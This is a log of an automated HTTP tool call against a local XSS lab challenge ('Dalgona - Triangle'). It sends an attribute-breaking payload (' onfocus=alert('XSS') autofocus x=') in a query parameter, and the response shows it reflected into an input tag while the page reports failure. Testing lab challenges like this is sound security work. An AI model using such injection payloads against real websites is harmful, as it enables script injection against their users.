# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: test_input_onfocus_quote_break
- **Call ID**: 3KlaKFKcXgzwcyGB9O942nfVQ4S

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=" onfocus=alert('XSS') autofocus x="
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32834/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32834/page)
[info] request packet (232 bytes):
GET /page?name=%22+onfocus%3Dalert%28%27XSS%27%29+autofocus+x%3D%22 HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32834 is open
[info] dns: 171ns, connect: 385.016µs, server: 184.172722ms, total: 185.879989ms
[info] response: HTTP/1.0 200 OK (body size: 931)
[info] response packet [size:1086] saved to /home/djx/yakit-projects/temp/http-response-3283032719.txt
[info] response packet (1086 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:09:03 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="" onfocus=alert() autofocus x="">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
